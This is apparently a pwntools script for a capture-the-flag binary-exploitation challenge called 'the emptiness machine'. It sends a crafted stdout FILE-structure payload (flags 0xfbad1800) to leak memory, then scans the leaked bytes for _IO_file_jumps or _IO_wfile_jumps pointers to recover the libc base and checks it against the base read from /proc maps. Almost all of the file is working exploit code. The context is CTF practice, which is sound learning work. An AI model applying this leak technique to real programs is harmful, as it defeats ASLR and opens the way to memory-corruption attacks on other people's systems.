from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

p = process([loader, '--library-path', libc_dir, elf.path], level='error')
# Read real libc base from proc maps
maps = open(f"/proc/{p.pid}/maps").read()
real_libc_base = int([line for line in maps.splitlines() if "libc.so" in line and "r--p" in line][0].split("-")[0], 16)

p.recvuntil(b": ")
payload1 = p32(0xfbad1800) + p32(0) + p64(0)*3 + b"\x00"
p.sendline(payload1)

data = p.recvrepeat(1.5)

# Find _IO_file_jumps or _IO_wfile_jumps in data
# _IO_file_jumps relative offset in libc is 0x202030
# _IO_wfile_jumps relative offset in libc is 0x202228

found_base = None

for i in range(175, len(data) - 7):
    val = u64(data[i:i+8])
    if (val & 0xfff) == (libc.symbols['_IO_file_jumps'] & 0xfff):
        base = val - libc.symbols['_IO_file_jumps']
        if base == real_libc_base:
            print(f"[+] FOUND LIBC BASE VIA _IO_file_jumps at leak index {i} (offset {i-175}): {hex(base)}")
            found_base = base
            break
    elif (val & 0xfff) == (libc.symbols['_IO_wfile_jumps'] & 0xfff):
        base = val - libc.symbols['_IO_wfile_jumps']
        if base == real_libc_base:
            print(f"[+] FOUND LIBC BASE VIA _IO_wfile_jumps at leak index {i} (offset {i-175}): {hex(base)}")
            found_base = base
            break

print("Calculated libc_base matches real_libc_base:", found_base == real_libc_base)
p.close()
